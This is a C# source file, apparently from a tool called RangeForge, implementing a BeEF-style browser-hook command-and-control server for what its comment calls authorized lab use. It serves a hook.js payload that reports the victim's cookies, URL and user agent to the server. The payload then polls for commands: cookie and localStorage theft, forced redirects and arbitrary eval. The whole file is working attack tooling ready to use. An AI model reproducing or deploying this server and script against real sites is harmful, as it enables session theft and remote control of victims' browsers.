using System.Collections.Concurrent;
using System.Net;
using System.Net.NetworkInformation;
using System.Net.Sockets;
using System.Text;
using System.Text.Json;

namespace RangeForge.Execution.Hook;

public sealed class HookedBrowser
{
    public string Id { get; set; } = "";
    public string Ip { get; set; } = "";
    public string UserAgent { get; set; } = "";
    public string Url { get; set; } = "";
    public string Cookies { get; set; } = "";
    public string Screen { get; set; } = "";
    public DateTime FirstSeen { get; set; } = DateTime.Now;
    public DateTime LastSeen { get; set; } = DateTime.Now;
    public bool Online => (DateTime.Now - LastSeen).TotalSeconds < 12;
}

public sealed class HookCommand
{
    public int CmdId { get; set; }
    public string Type { get; set; } = "";
    public string Payload { get; set; } = "";
}

public sealed class HookResult
{
    public string BrowserId { get; set; } = "";
    public int CmdId { get; set; }
    public string Type { get; set; } = "";
    public string Data { get; set; } = "";
    public DateTime Time { get; set; } = DateTime.Now;
}

/// <summary>
/// A minimal browser-hook C2 (BeEF-style) for authorized lab use. Serves hook.js;
/// hooked browsers register, poll for command modules, and post back results. Raw
/// TCP so it binds to the LAN without HTTP.sys urlacl. Authorized targets only.
/// </summary>
public sealed class BeefServer
{
    private TcpListener? _listener;
    private CancellationTokenSource? _cts;
    private int _port;
    private int _cmdCounter;

    private readonly ConcurrentDictionary<string, HookedBrowser> _browsers = new();
    private readonly ConcurrentDictionary<string, ConcurrentQueue<HookCommand>> _queues = new();

    public event Action? OnBrowsersChanged;
    public event Action<HookResult>? OnResult;

    public bool IsRunning => _listener != null;
    public IReadOnlyCollection<HookedBrowser> Browsers => _browsers.Values.ToList();

    public string LanIp { get; private set; } = "127.0.0.1";
    public string HookUrl => $"http://{LanIp}:{_port}/hook.js";
    public string HookSnippet => $"<script src=\"{HookUrl}\"></script>";

    public void Start(int port)
    {
        Stop();
        _port = port;
        LanIp = DetectLanIp();
        _cts = new CancellationTokenSource();
        _listener = new TcpListener(IPAddress.Any, port);
        _listener.Start();
        _ = AcceptLoop(_listener, _cts.Token);
    }

    public void Stop()
    {
        try { _cts?.Cancel(); _listener?.Stop(); } catch { }
        _listener = null; _cts = null;
    }

    public int QueueCommand(string browserId, string type, string payload)
    {
        var id = System.Threading.Interlocked.Increment(ref _cmdCounter);
        _queues.GetOrAdd(browserId, _ => new()).Enqueue(new HookCommand { CmdId = id, Type = type, Payload = payload });
        return id;
    }

    public int QueueForAll(string type, string payload)
    {
        int last = 0;
        foreach (var b in _browsers.Keys) last = QueueCommand(b, type, payload);
        return last;
    }

    // ---------------- server loop ----------------

    private async Task AcceptLoop(TcpListener listener, CancellationToken ct)
    {
        while (!ct.IsCancellationRequested)
        {
            TcpClient client;
            try { client = await listener.AcceptTcpClientAsync(ct); }
            catch { break; }
            _ = Task.Run(() => Handle(client, ct));
        }
    }

    private async Task Handle(TcpClient client, CancellationToken ct)
    {
        using (client)
        {
            try
            {
                var ip = (client.Client.RemoteEndPoint as IPEndPoint)?.Address.ToString() ?? "?";
                using var s = client.GetStream();
                var (method, target, headers, body) = await ReadRequest(s, ct);
                if (method is null) return;

                if (method == "OPTIONS") { await Write(s, 204, "text/plain", "", ct); return; }

                if (target.StartsWith("/hook.js")) { await Write(s, 200, "application/javascript", HookJs(), ct); return; }
                if (target.StartsWith("/hook/register")) { await Register(ip, body); await Write(s, 200, "application/json", "{\"ok\":true}", ct); return; }
                if (target.StartsWith("/hook/poll")) { await Write(s, 200, "application/json", Poll(target), ct); return; }
                if (target.StartsWith("/hook/result")) { Result(body); await Write(s, 200, "application/json", "{\"ok\":true}", ct); return; }

                await Write(s, 404, "text/plain", "RangeForge hook", ct);
            }
            catch { }
        }
    }

    private Task Register(string ip, string body)
    {
        try
        {
            var j = JsonDocument.Parse(string.IsNullOrWhiteSpace(body) ? "{}" : body).RootElement;
            var id = Get(j, "id"); if (string.IsNullOrEmpty(id)) return Task.CompletedTask;
            var b = _browsers.GetOrAdd(id, _ => new HookedBrowser { Id = id, Ip = ip });
            b.Ip = ip; b.UserAgent = Get(j, "ua"); b.Url = Get(j, "url");
            b.Cookies = Get(j, "cookies"); b.Screen = Get(j, "screen"); b.LastSeen = DateTime.Now;
            OnBrowsersChanged?.Invoke();
        }
        catch { }
        return Task.CompletedTask;
    }

    private string Poll(string target)
    {
        var id = QueryValue(target, "id");
        if (id is null) return "[]";
        if (_browsers.TryGetValue(id, out var b)) { b.LastSeen = DateTime.Now; OnBrowsersChanged?.Invoke(); }
        if (!_queues.TryGetValue(id, out var q)) return "[]";
        var pending = new List<HookCommand>();
        while (q.TryDequeue(out var c)) pending.Add(c);
        return JsonSerializer.Serialize(pending);
    }

    private void Result(string body)
    {
        try
        {
            var j = JsonDocument.Parse(body).RootElement;
            var r = new HookResult
            {
                BrowserId = Get(j, "id"),
                CmdId = j.TryGetProperty("cmdId", out var c) && c.TryGetInt32(out var ci) ? ci : 0,
                Type = Get(j, "type"),
                Data = Get(j, "data")
            };
            OnResult?.Invoke(r);
        }
        catch { }
    }

    // ---------------- hook.js ----------------

    private string HookJs() => """
(function(){
  var S="__BASE__";
  var id=localStorage.getItem('rf_hook')||('rf-'+Math.random().toString(36).slice(2,10));
  try{localStorage.setItem('rf_hook',id);}catch(e){}
  function post(p,b){return fetch(S+p,{method:'POST',body:JSON.stringify(b)}).catch(function(){});}
  function reg(){return post('/hook/register',{id:id,ua:navigator.userAgent,url:location.href,cookies:document.cookie,screen:screen.width+'x'+screen.height});}
  function run(c){var out;try{switch(c.Type||c.type){
    case 'alert': alert(c.Payload||c.payload); out='shown'; break;
    case 'cookies': out=document.cookie; break;
    case 'url': out=location.href; break;
    case 'title': out=document.title; break;
    case 'redirect': out='redirecting'; location.href=(c.Payload||c.payload); break;
    case 'localStorage': out=JSON.stringify(localStorage); break;
    case 'eval': out=String(eval(c.Payload||c.payload)); break;
    default: out='unknown';}
    post('/hook/result',{id:id,cmdId:(c.CmdId||c.cmdId),type:(c.Type||c.type),data:String(out)});
  }catch(e){post('/hook/result',{id:id,cmdId:(c.CmdId||c.cmdId),type:(c.Type||c.type),data:'ERR '+e});}}
  function poll(){fetch(S+'/hook/poll?id='+id).then(function(r){return r.json();}).then(function(cs){(cs||[]).forEach(run);}).catch(function(){});}
  reg();poll();setInterval(function(){reg();poll();},3000);
})();
""".Replace("__BASE__", $"http://{LanIp}:{_port}");

    // ---------------- helpers ----------------

    private static string Get(JsonElement j, string name)
        => j.TryGetProperty(name, out var v) && v.ValueKind == JsonValueKind.String ? v.GetString() ?? "" : "";

    private static string? QueryValue(string target, string key)
    {
        var q = target.IndexOf('?'); if (q < 0) return null;
        foreach (var pair in target[(q + 1)..].Split('&'))
        { var kv = pair.Split('=', 2); if (kv[0] == key) return kv.Length > 1 ? Uri.UnescapeDataString(kv[1]) : ""; }
        return null;
    }

    private static string DetectLanIp()
    {
        try
        {
            foreach (var ni in NetworkInterface.GetAllNetworkInterfaces())
            {
                if (ni.OperationalStatus != OperationalStatus.Up) continue;
                if (ni.NetworkInterfaceType == NetworkInterfaceType.Loopback) continue;
                foreach (var ua in ni.GetIPProperties().UnicastAddresses)
                    if (ua.Address.AddressFamily == AddressFamily.InterNetwork &&
                        !ua.Address.ToString().StartsWith("169.254"))
                        return ua.Address.ToString();
            }
        }
        catch { }
        return "127.0.0.1";
    }

    private static async Task<(string? method, string target, List<KeyValuePair<string, string>> headers, string body)>
        ReadRequest(Stream s, CancellationToken ct)
    {
        var buf = new List<byte>(1024); var one = new byte[1]; int matched = 0;
        while (true)
        {
            int n = await s.ReadAsync(one, ct);
            if (n == 0) return (null, "", new(), "");
            buf.Add(one[0]);
            matched = one[0] switch
            {
                (byte)'\r' when matched is 0 or 2 => matched + 1,
                (byte)'\n' when matched is 1 or 3 => matched + 1,
                _ => 0
            };
            if (matched == 4) break;
            if (buf.Count > 64 * 1024) return (null, "", new(), "");
        }
        var lines = Encoding.ASCII.GetString(buf.ToArray()).Split("\r\n");
        var rl = lines[0].Split(' ');
        if (rl.Length < 2) return (null, "", new(), "");
        var headers = new List<KeyValuePair<string, string>>();
        int len = 0;
        for (int i = 1; i < lines.Length; i++)
        {
            var c = lines[i].IndexOf(':'); if (c <= 0) continue;
            var k = lines[i][..c].Trim(); var v = lines[i][(c + 1)..].Trim();
            headers.Add(new(k, v));
            if (k.Equals("Content-Length", StringComparison.OrdinalIgnoreCase)) int.TryParse(v, out len);
        }
        string body = "";
        if (len > 0)
        {
            var bb = new byte[len]; int off = 0;
            while (off < len) { int n = await s.ReadAsync(bb.AsMemory(off, len - off), ct); if (n == 0) break; off += n; }
            body = Encoding.UTF8.GetString(bb);
        }
        return (rl[0], rl[1], headers, body);
    }

    private static async Task Write(Stream s, int code, string contentType, string body, CancellationToken ct)
    {
        var b = Encoding.UTF8.GetBytes(body);
        var head = $"HTTP/1.1 {code} OK\r\nContent-Type: {contentType}\r\nContent-Length: {b.Length}\r\n" +
                   "Access-Control-Allow-Origin: *\r\nAccess-Control-Allow-Methods: GET, POST, OPTIONS\r\n" +
                   "Access-Control-Allow-Headers: *\r\nConnection: close\r\n\r\n";
        await s.WriteAsync(Encoding.ASCII.GetBytes(head), ct);
        if (b.Length > 0) await s.WriteAsync(b, ct);
        await s.FlushAsync(ct);
    }
}
